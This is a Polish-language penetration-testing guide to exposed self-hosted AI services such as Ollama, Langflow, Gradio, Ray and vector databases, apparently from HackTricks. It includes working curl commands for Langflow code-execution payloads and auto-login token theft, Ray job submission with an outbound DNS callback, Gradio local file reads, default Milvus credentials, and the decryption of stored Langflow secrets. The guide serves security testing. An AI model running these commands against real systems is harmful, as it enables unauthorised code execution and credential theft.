# <span class="translation-source-anchor" id="exposed-self-hosted-ai-services"></span>Ujawnione usługi AI hostowane samodzielnie

{{#include ../banners/hacktricks-training.md}}

Zespoły tworzące funkcje AI często uruchamiają własne środowiska wykonawcze modeli, narzędzia do tworzenia agentów, demonstracyjne interfejsy użytkownika, klastry obliczeniowe i wektorowe bazy danych. Wiele z tych narzędzi zaprojektowano z myślą o laptopie lub zamkniętej sieci laboratoryjnej, dlatego **domyślnie nie mają uwierzytelniania** albo są dostarczane z włączonym skrótem uwierzytelniania. Gdy atakujący może uzyskać dostęp do takiej usługi, skutki zwykle należą do jednej z następujących kategorii:

- Bezpłatne korzystanie z procesorów GPU i modeli oraz kradzież modeli prywatnych.
- Wyciek promptów, dokumentów i wektorów osadzeń.
- Ujawnienie sekretów ze środowiska procesu (kluczy dostawców LLM, poświadczeń chmurowych).
- Wykonanie kodu, ponieważ niektóre z tych interfejsów API uruchamiają kod **w ramach swojej funkcjonalności**.

Ta strona opisuje, jak znaleźć te usługi i co testować w każdym typie API. Informacje o zabezpieczaniu samodzielnie hostowanego serwera wnioskowania i wycieku `/slots` w llama.cpp znajdziesz w artykule [zabezpieczanie samodzielnie hostowanego wnioskowania LLM](AI-Self-Hosted-LLM-Inference-Hardening.md#prompt-leakage-via-debug-and-monitoring-endpoints). Informacje o złośliwych plikach modeli znajdziesz w artykule [RCE w modelach AI](AI-Models-RCE.md).

## <span class="translation-source-anchor" id="fingerprinting"></span>Identyfikacja

Wyślij te żądania bez poświadczeń. Odpowiedź JSON zawierająca oczekiwane pola pozwala zidentyfikować produkt, a często także jego wersję, co wskazuje, które z poniższych kontroli mają zastosowanie. Porty to udokumentowane wartości domyślne albo porty używane w oficjalnych przykładach uruchomienia przykładach.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)[[12]](#references)[[13]](#references)[[14]](#references)</sup>

| Produkt | Typowy port | Żądanie nieuwierzytelnione | Co pozwala go zidentyfikować |
| --- | --- | --- | --- |
| Ollama | 11434 | `GET /api/version`, `GET /api/tags` | JSON z wersją, lista modeli lokalnych |
| Langflow | 7860 | `GET /api/v1/version` | JSON z wersją Langflow |
| Gradio | 7860 | `GET /config` | Konfiguracja aplikacji z wersją Gradio i identyfikatorami komponentów |
| Panel Ray | 8265 | `GET /api/version`, `GET /api/jobs/` | `ray_version`, lista przesłanych zadań |
| Chroma | 8000 | `GET /api/v2/heartbeat`, `GET /api/v2/version` | Wartość heartbeat, wersja Chroma |
| Qdrant | 6333 | `GET /`, `GET /collections` | Wersja Qdrant, lista kolekcji |
| Weaviate | - | `GET /v1/meta`, `GET /v1/schema` | Wersja Weaviate, klasy |
| Milvus | 19530 | `POST /v2/vectordb/collections/list` | Lista kolekcji lub błąd uwierzytelniania |

Usługi te są również często udostępniane za odwrotnym serwerem proxy pod prefiksem ścieżki (na przykład `/ollama/` lub `/ray/`), dlatego ponów żądania z każdym znalezionym w pakietach JavaScript lub dokumentacji API prefiksem.

## <span class="translation-source-anchor" id="unauthenticated-inference-and-model-management-apis"></span>Niezabezpieczone uwierzytelnianiem interfejsy API do wnioskowania i zarządzania modelami

Środowiska uruchomieniowe modeli zwykle udostępniają jeden interfejs API REST łączący trasy wnioskowania z trasami administracyjnymi. Ollama to dobry przykład. Nie ma wbudowanego uwierzytelniania i domyślnie nasłuchuje pod adresem `127.0.0.1:11434`, a `OLLAMA_HOST` zmienia adres nasłuchiwania.<sup>[[1]](#references)[[15]](#references)</sup> Oficjalny obraz Dockera ustawia wewnątrz kontenera `OLLAMA_HOST=0.0.0.0:11434`, deklaruje `EXPOSE 11434` i nie zawiera instrukcji `USER`, więc serwer działa w kontenerze jako root.<sup>[[16]](#references)</sup> `EXPOSE` nie publikuje portu na hoście, dlatego dostępność z hosta zależy od wdrożenia. Udokumentowane polecenia `docker run` używają `-p 11434:11434`, a Docker publikuje takie mapowanie na wszystkich interfejsach hosta, chyba że podano adres IP hosta.<sup>[[17]](#references)[[18]](#references)</sup>

Co każda grupa tras umożliwia atakującemu:<sup>[[2]](#references)</sup>

| Trasy | Skutki braku uwierzytelniania |
| --- | --- |
| `GET /api/tags`, `GET /api/ps` | Lista modeli lokalnych i załadowanych, w tym prywatnych modeli niestandardowych |
| `POST /api/show` | Szczegóły modelu, w tym Modelfile, szablon i **prompt systemowy** |
| `POST /api/generate`, `/api/chat`, `/api/embed` | Bezpłatne wnioskowanie na sprzęcie ofiary |
| `POST /api/pull`, `/api/push` | Spowodowanie, że serwer pobierze model z rejestru wybranego przez atakującego lub prześle do niego model |
| `POST /api/create`, `/api/copy`, `DELETE /api/delete` | Tworzenie, nadpisywanie lub usuwanie modeli |

```bash
curl -s http://target:11434/api/tags
curl -s http://target:11434/api/show -d '{"model":"<name from /api/tags>"}'
# Outbound fetch to a registry you control: only look for the callback
curl -s http://target:11434/api/pull -d '{"model":"<your-host>/library/test:latest","insecure":true}'
```

Lista modeli zwrócona bez danych uwierzytelniających już dowodzi, że usługa jest narażona. Niestandardowe modele często zawierają wewnętrzny prompt systemowy w `/api/show`. Pobranie z Twojego hosta dowodzi, że serwer pobiera manifesty z rejestrów wskazanych przez atakującego. Wysłanie `/api/push` do Twojego rejestru zmienia ujawnienie w kradzież modelu. Nie wywołuj tras tworzenia ani usuwania na rzeczywistych celach.

Pobieranie z rejestrów stanowi też powierzchnię ataku na parser, ponieważ serwer zapisuje obiekty blob, używając wartości z manifestu zdalnego. W przypadku Probllama (CVE-2024-37032, poprawiona w Ollama 0.1.34) wartość `digest` manifestu była używana jako nazwa pliku bez walidacji. Złośliwy rejestr mógł więc zapisywać pliki poza katalogiem blobów, używając sekwencji `../`. Wysłanie spreparowanego manifestu, którego wartość digest wskazywała na plik lokalny, ujawniało ten plik rejestrowi atakującego. Wiz uzyskał zdalne wykonanie kodu (RCE) w Dockerze, gdzie serwer działa jako root, zapisując bibliotekę współdzieloną i dodając ją do `/etc/ld.so.preload`, a następnie wywołując `/api/chat`, aby nowy proces ją załadował.<sup>[[15]](#references)</sup> Gdy środowisko uruchomieniowe może pobierać dane z dowolnych rejestrów, sprawdź, jak zamienia pola manifestu na ścieżki.

## <span class="translation-source-anchor" id="apis-that-execute-code-by-design"></span>API zaprojektowane do wykonywania kodu

Powiązane: [Nadpisywanie kodu przepływu pracy dla poszczególnych żądań we Flowise](../pentesting-web/server-side-javascript-injection.md#per-request-workflow-code-overrides-flowise).

### <span class="translation-source-anchor" id="job-submission-apis"></span>Interfejsy API do przesyłania zadań

Rozproszone platformy obliczeniowe traktują wykonywanie kodu jako swoją główną funkcję. API Ray Jobs na porcie panelu (8265) przyjmuje polecenie powłoki `entrypoint` i uruchamia je w klastrze.<sup>[[19]](#references)</sup> Badanie Oligo ShadowRay informuje, że API Jobs nie ma autoryzacji, a panel nasłuchuje na `0.0.0.0`. Związane z tym CVE-2023-48022 jest przedmiotem sporu, ponieważ Ray zakłada, że działa wyłącznie w kontrolowanej sieci.<sup>[[20]](#references)</sup> W wersji 2.52.0 Ray dodał opcjonalne uwierzytelnianie tokenem (`RAY_AUTH_MODE=token`). W Ray 2.59 jest ono domyślnie włączone dla lokalnych klastrów uruchamianych za pomocą `ray.init()`; polecenie `ray start --head` może jednak nadal uruchomić klaster bez uwierzytelniania, jeśli token jest niedostępny. Ray dokumentuje szersze wdrożenie domyślnego uwierzytelniania w wersji 2.61, dlatego sprawdź wdrożoną wersję i tryb uruchomienia, zamiast zakładać, że panel jest dostępny bez ograniczeń.<sup>[[21]](#references)</sup>

```bash
curl -s http://target:8265/api/version
curl -s http://target:8265/api/jobs/   # existing entrypoints often contain secrets
# Only if the scope allows code execution: DNS callback as proof
curl -s -X POST http://target:8265/api/jobs/ -H 'Content-Type: application/json' \
  -d '{"entrypoint":"nslookup <oast-host>","runtime_env":{}}'
```

W starszych wersjach panele tego typu mają też pomocnicze trasy warte sprawdzenia. Przed Ray 2.8.1 trasa `/log_proxy?url=` pobierała dowolny adres URL HTTP(S) (SSRF umożliwiający dostęp do metadanych chmury), a `/api/v0/logs/file` przyjmowała dowolną ścieżkę `filename`; obie działały bez uwierzytelniania.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="code-validation-endpoints-that-run-function-definitions"></span>Punkty końcowe „walidacji” kodu, które wykonują definicje funkcji

Narzędzia do budowania agentów, które przyjmują niestandardowe komponenty Pythona, czasem „walidują” kod, analizując go za pomocą `ast` i uruchamiając wyłącznie definicje funkcji przez `exec()`. To nie jest bezpieczne. Python oblicza **dekoratory i wartości domyślne argumentów podczas definiowania funkcji**, więc umieszczony tam kod zostanie wykonany, nawet jeśli ciało funkcji nigdy się nie uruchomi. Trasa `POST /api/v1/validate/code` w Langflow działała w ten sposób i nie wymagała uwierzytelnienia przed wersją 1.3.0 (CVE-2025-3248). Spowodowanie wyjątku zawierającego wynik polecenia sprawia, że punkt końcowy zwraca ten wynik w odpowiedzi:<sup>[[22]](#references)</sup>

```bash
# Decorator variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code": "@exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")\ndef foo():\n  pass"}'
# Default-argument variant
curl -s -X POST -H 'Content-Type: application/json' http://target:7860/api/v1/validate/code \
  -d '{"code":"def foo(cmd=exec(\"raise Exception(__import__(\\\"subprocess\\\").check_output(\\\"id\\\"))\")):\n  pass"}'
```

Sprawdź, czy każdy punkt końcowy kompilujący, lintujący lub „sprawdzający” kod użytkownika nie stosuje tego wzorca, i jako dowód wykorzystaj najlepiej wywołanie zwrotne DNS.

#### <span class="translation-source-anchor" id="recover-encrypted-langflow-variables"></span>Odzyskiwanie zaszyfrowanych zmiennych Langflow

Po uzyskaniu możliwości wykonywania kodu w procesie Langflow poszukaj jego bazy danych i sekretu instancji w `LANGFLOW_SECRET_KEY` lub wygenerowanym pliku `secret_key`.<sup>[[34]](#references)[[37]](#references)</sup> Plik został znaleziony w zgłoszonym kontenerze pod ścieżką `/app/data/.cache/langflow/secret_key`, ale obie ścieżki zależą od wdrożenia.<sup>[[34]](#references)</sup> Langflow szyfruje wiersze typu `Credential` w tabeli `variable` za pomocą Fernet.<sup>[[34]](#references)[[36]](#references)</sup> Odpytaj te wiersze i użyj `user_id`, aby ustalić właściciela każdego zapisanego sekretu.<sup>[[37]](#references)</sup>

```sql
SELECT name, user_id, value FROM variable WHERE type = 'Credential';
```

Użyj pomocniczej funkcji deszyfrującej zainstalowanej wersji Langflow, zamiast przekazywać sekret instancji bezpośrednio do Fernet.<sup>[[34]](#references)[[35]](#references)</sup> Do wersji 1.10.0 krótkie sekrety (krótsze niż 32 znaki) tworzyły klucz Fernet za pomocą inicjalizowanego ziarna generatora `random` w Pythonie. Od wersji 1.10.1 nowo szyfrowane dane korzystają z klucza uzyskanego za pomocą SHA-256, a `get_fernet_for_decryption()` nadal może odczytywać starsze szyfrogramy, korzystając z mechanizmu awaryjnego dla starszego klucza.<sup>[[34]](#references)[[35]](#references)</sup> Dłuższe sekrety podlegają osobnej procedurze dopełniania base64, dlatego prawidłowy sposób wyprowadzania klucza zależy zarówno od jego długości, jak i wersji.<sup>[[34]](#references)[[35]](#references)</sup> Aby uzyskać dalszy dostęp z tego samego kontenera, zobacz [ekspozycję gniazda środowiska uruchomieniowego](../linux-hardening/containers-namespaces/container-security/runtime-api-and-daemon-exposure.md) oraz [metadane instancji chmurowej](../linux-hardening/post-exploitation/cloud-instance-metadata.md).

### <span class="translation-source-anchor" id="auto-login-and-default-superuser-token-routes"></span>Trasy automatycznego logowania i domyślnego tokena superużytkownika

Narzędzia dla jednego użytkownika często zawierają skrót, który loguje każdego odwiedzającego jako administratora. W Langflow, gdy włączona jest opcja `AUTO_LOGIN`, `GET /api/v1/auto_login` zwraca tokeny domyślnego superużytkownika każdemu wywołującemu. Gdy jest wyłączona, trasa zwraca komunikat `Auto login is disabled.`.<sup>[[23]](#references)</sup> W Langflow OSS w wersjach od 1.0.0 do 1.10.0 była domyślnie włączona (CVE-2026-9103). Połączenie tej metody z opisaną wyżej uwierzytelnioną trasą walidacji kodu ponownie umożliwia nieuwierzytelnione zdalne wykonanie kodu (RCE) (CVE-2026-9198, zgłoszone przez Harisha Kollę).<sup>[[24]](#references)[[25]](#references)[[33]](#references)</sup> Aktualne oficjalne pakiety wydań i obrazy Dockera wyłączają automatyczne logowanie i wymagają hasła superużytkownika, ale w gałęziach deweloperskich pozostaje ono włączone.<sup>[[3]](#references)</sup>

```bash
TOKEN=$(curl -s http://target:7860/api/v1/auto_login | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" http://target:7860/api/v1/users/whoami
```

Nawet bez możliwości wykonania kodu token superużytkownika zapewnia dostęp do wszystkich przepływów i zapisanych poświadczeń dostawców. Informacje o powiązanym sprawdzeniu warunków wstępnych w testach automatycznych znajdziesz w artykule [Web Black-Box AI Pentester Bots](Web-Black-Box-AI-Pentester-Bots.md).

## <span class="translation-source-anchor" id="file-serving-and-rpc-routes-in-ml-demo-uis"></span>Trasy udostępniania plików i RPC w interfejsach demonstracyjnych ML

Frameworki demonstracyjne ML udostępniają przesłane i wygenerowane pliki za pośrednictwem ogólnej trasy oraz pozwalają frontendowi wywoływać pomocnicze funkcje komponentów po stronie serwera. Gradio udostępnia w tym celu `/config`, `/upload` i `/file=<path>`.<sup>[[5]](#references)</sup> Warto przetestować dwa wzorce w każdym podobnym frameworku:

- **Wyjście poza podkatalog przesyłania:** jeśli trasa plików sprawdza jedynie, czy ścieżka zaczyna się w katalogu tymczasowym, prześlij plik, aby utworzyć podkatalog, a następnie wyjdź z niego za pomocą `../` lub `%2e%2e%2f`. Gradio w wersjach od 4.0 do 4.10 (CVE-2023-51449) było podatne na ten atak.<sup>[[26]](#references)[[27]](#references)</sup> Wyślij żądanie za pomocą `curl --path-as-is`, aby klient nie normalizował ścieżki.
- **Dowolne wywoływanie metod:** punkt końcowy wywołujący `getattr(component, fn_name)` z danymi wejściowymi użytkownika pozwala atakującemu wywoływać wewnętrzne funkcje pomocnicze. Przed wersją 4.13.0 trasa Gradio `/component_server` działała w ten sposób. W wersjach od 4.3 do 4.12 funkcja `move_resource_to_block_cache` kopiowała dowolny plik lokalny do pamięci podręcznej, skąd można go było pobrać przez `/file=`. W wersjach od 3.47 do 3.50.2 inne funkcje pomocnicze umożliwiały odczyt plików i SSRF z pełnym odczytem.<sup>[[26]](#references)[[28]](#references)</sup> Poprawiony serwer zwraca komunikat `Function not found.` w przypadku funkcji pomocniczych, które nie są oznaczone jako funkcje serwerowe.<sup>[[28]](#references)</sup>

```bash
curl -s http://target:7860/config | jq '.components[].id'
curl -s http://target:7860/component_server -H 'Content-Type: application/json' \
  -d '{"component_id":"1","data":"/etc/hostname","fn_name":"move_resource_to_block_cache","session_hash":"aaa"}'
curl -s 'http://target:7860/file=<returned_path>'
```

W Hugging Face Spaces sekrety Space są zmiennymi środowiskowymi, dlatego `/proc/self/environ` jest najcenniejszym plikiem. Horizon3 odczytało go, używając nagłówka HTTP `Range`.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="vector-databases-used-by-rag"></span>Wektorowe bazy danych używane w RAG

RAG przechowuje fragmenty oryginalnych dokumentów, ich wektory osadzeń i metadane w wektorowej bazie danych, a asystent umieszcza w swoim promptcie najlepiej dopasowane wyniki. Dostęp do odczytu ujawnia więc **prywatne dokumenty w postaci zwykłego tekstu**. Dostęp do zapisu pozwala atakującemu wstawiać fragmenty, które później są pobierane do promptów innych użytkowników, co stanowi trwałą pośrednią iniekcję promptu (zob. [Prompty AI](AI-Prompts.md#third-party-or-indirect-prompt-injection)).

W przypadku samodzielnie hostowanych wektorowych baz danych sprawdź, czy skonfigurowano uwierzytelnianie lub włączono dostęp anonimowy:

- **Qdrant**: instancje wdrożone samodzielnie nasłuchują na wszystkich interfejsach i nie wymagają uwierzytelniania. Po skonfigurowaniu klucz należy przekazywać w nagłówku `api-key` lub jako `Authorization: Bearer`. Dostępne mogą być klucze tylko do odczytu i ograniczone do konkretnej kolekcji.<sup>[[11]](#references)</sup>
- **Chroma**: uwierzytelnianie jest domyślnie wyłączone. Uwierzytelnianie tokenem korzysta z nagłówka `Authorization` lub `X-Chroma-Token`.<sup>[[29]](#references)</sup>
- **Weaviate**: gdy dostęp anonimowy jest włączony, żądania bez danych uwierzytelniających są uwierzytelniane jako `user: anonymous` i otrzymują uprawnienia przypisane temu użytkownikowi.<sup>[[30]](#references)</sup>
- **Milvus**: uwierzytelnianie jest wyłączone, chyba że `common.security.authorizationEnabled` ma wartość `true`. Po jego włączeniu domyślny użytkownik `root` ma hasło `Milvus`, a format tokena to `username:password`.<sup>[[31]](#references)[[14]](#references)</sup>

Odpowiedź zawierająca prywatne dane bez danych uwierzytelniających wskazuje na ich ujawnienie. Jeśli uwierzytelnianie jest włączone, osobno sprawdź, czy domyślne konto nie pozostało bez zmian:<sup>[[12]](#references)[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
curl -s http://target:6333/collections
curl -s -X POST http://target:6333/collections/<name>/points/scroll -H 'Content-Type: application/json' -d '{"limit":3,"with_payload":true}'
curl -s http://target:8000/api/v2/tenants/default_tenant/databases/default_database/collections
curl -s 'http://target:<weaviate-port>/v1/objects?limit=3'
curl -s -X POST http://target:19530/v2/vectordb/collections/list -H 'Authorization: Bearer root:Milvus' -H 'Content-Type: application/json' -d '{}'
```

Sprawdź, czy ładunki zawierają tekst dokumentów, identyfikatory użytkowników lub nazwy dzierżawców. Aby wykazać możliwość zapisu bez zanieczyszczania danych produkcyjnych, utwórz i natychmiast usuń pustą kolekcję o jednoznacznej nazwie — i rób to tylko wtedy, gdy pozwala na to zakres testu.

Uwierzytelnianie na tych serwerach może być również sprawdzane zbyt późno. W serwerze Chroma opartym na Pythonie i FastAPI (od wersji 1.0.0 co najmniej do 1.5.8, CVE-2026-45829) trasa tworzenia kolekcji inicjowała funkcję osadzającą dostarczoną przez klienta przed sprawdzeniem uwierzytelnienia. Konfiguracja wskazująca na kontrolowany przez atakującego model Hugging Face z ustawieniem `trust_remote_code: true` uruchamiała kod atakującego, nawet gdy żądanie było odrzucane. Frontend w Rust nie był podatny.<sup>[[32]](#references)</sup> Gdy żądanie zawiera konfigurację modelu lub wtyczki, przetestuj je bez danych uwierzytelniających i sprawdź, czy następuje żądanie wychodzące do repozytorium modelu.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [FAQ Ollamy](https://github.com/ollama/ollama/blob/main/docs/faq.mdx)
- [2] [Dokumentacja API Ollamy](https://github.com/ollama/ollama/blob/main/docs/api.md)
- [3] [Plik README Langflow](https://github.com/langflow-ai/langflow/blob/main/README.md)
- [4] [Kod źródłowy Langflow — punkty końcowe API v1](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/endpoints.py)
- [5] [Kod źródłowy Gradio — routes.py](https://github.com/gradio-app/gradio/blob/main/gradio/routes.py)
- [6] [Kod źródłowy Gradio — http_server.py](https://github.com/gradio-app/gradio/blob/main/gradio/http_server.py)
- [7] [Kod źródłowy Ray — job_head.py](https://github.com/ray-project/ray/blob/master/python/ray/dashboard/modules/job/job_head.py)
- [8] [Bishop Fox — Ray, wersje 2.6.3 i 2.8.0](https://bishopfox.com/blog/ray-versions-2-6-3-2-8-0)
- [9] [Kod źródłowy Chroma — domyślne ustawienia klienta Python](https://github.com/chroma-core/chroma/blob/main/chromadb/__init__.py)
- [10] [Kod źródłowy Chroma — trasy serwera FastAPI](https://github.com/chroma-core/chroma/blob/main/chromadb/server/fastapi/__init__.py)
- [11] [Qdrant — bezpieczeństwo](https://qdrant.tech/documentation/security/)
- [12] [Specyfikacja OpenAPI Qdrant](https://github.com/qdrant/qdrant/blob/master/docs/redoc/master/openapi.json)
- [13] [Specyfikacja OpenAPI Weaviate](https://github.com/weaviate/weaviate/blob/main/openapi-specs/schema.json)
- [14] [Milvus — łączenie się z serwerem Milvus](https://milvus.io/docs/connect-to-milvus-server.md)
- [15] [Wiz — Probllama: podatność na zdalne wykonanie kodu w Ollamie (CVE-2024-37032)](https://www.wiz.io/blog/probllama-ollama-vulnerability-cve-2024-37032)
- [16] [Plik Dockerfile Ollamy](https://github.com/ollama/ollama/blob/main/Dockerfile)
- [17] [Dokumentacja Docker Ollamy](https://github.com/ollama/ollama/blob/main/docs/docker.mdx)
- [18] [Docker - Publishing and exposing ports](https://docs.docker.com/get-started/docker-concepts/running-containers/publishing-ports/)
- [19] [REST API zadań Ray](https://docs.ray.io/en/latest/cluster/running-applications/job-submission/rest.html)
- [20] [Oligo — ShadowRay: pierwsza znana kampania ataków na obciążenia AI, wykorzystująca podatne systemy w rzeczywistych warunkach](https://www.oligo.security/blog/shadowray-attack-ai-workloads-actively-exploited-in-the-wild)
- [21] [Uwierzytelnianie tokenem Ray](https://docs.ray.io/en/latest/ray-security/token-auth.html)
- [22] [Horizon3.ai — Niebezpieczne przy każdej prędkości: wykorzystanie funkcji Python Exec do zdalnego wykonania kodu bez uwierzytelniania w Langflow AI](https://horizon3.ai/attack-research/disclosures/unsafe-at-any-speed-abusing-python-exec-for-unauth-rce-in-langflow-ai/)
- [23] [Kod źródłowy Langflow — router logowania](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/api/v1/login.py)
- [24] [NVD — CVE-2026-9103](https://nvd.nist.gov/vuln/detail/CVE-2026-9103)
- [25] [NVD — CVE-2026-9198](https://nvd.nist.gov/vuln/detail/CVE-2026-9198)
- [26] [Horizon3.ai — Wykorzystywanie luk w odczycie plików w Gradio w celu kradzieży sekretów z Hugging Face Spaces](https://horizon3.ai/attack-research/disclosures/exploiting-file-read-vulnerabilities-in-gradio-to-steal-secrets-from-hugging-face-spaces/)
- [27] [Komunikat bezpieczeństwa Gradio GHSA-6qm2-wpxq-7qh2](https://github.com/gradio-app/gradio/security/advisories/GHSA-6qm2-wpxq-7qh2)
- [28] [Commit z poprawką Gradio dla `/component_server`](https://github.com/gradio-app/gradio/commit/24a583688046867ca8b8b02959c441818bdb34a2)
- [29] [Chroma Cookbook — uwierzytelnianie natywne dla Chroma](https://cookbook.chromadb.dev/security/legacy-auth/)
- [30] [Weaviate — uwierzytelnianie](https://docs.weaviate.io/weaviate/configuration/authentication)
- [31] [Milvus — uwierzytelnianie dostępu użytkowników](https://milvus.io/docs/authenticate.md)
- [32] [HiddenLayer — ChromaToast dostępny przed uwierzytelnieniem](https://www.hiddenlayer.com/research/chromatoast-served-pre-auth)
- [33] [Biuletyn bezpieczeństwa IBM — zdalne wykonanie kodu bez uwierzytelnienia przez obejście automatycznego logowania i walidacji kodu (CVE-2026-9198)](https://www.ibm.com/support/pages/node/7278927)
- [34] [Ostrzeżenie dotyczące Langflow — słabe wyprowadzanie klucza Fernet i odzyskiwanie danych uwierzytelniających](https://github.com/langflow-ai/langflow/security/advisories/GHSA-jxw3-mjmx-3pqm)
- [35] [Źródło dotyczące wyprowadzania klucza uwierzytelniania Langflow i odszyfrowywania](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/auth/utils.py)
- [36] [Źródło przechowywania zmiennych Langflow](https://github.com/langflow-ai/langflow/blob/main/src/backend/base/langflow/services/variable/service.py)
- [37] [VulnCheck — ten sam atakujący, inne wejście](https://www.vulncheck.com/blog/microsoft-secret-hunter)
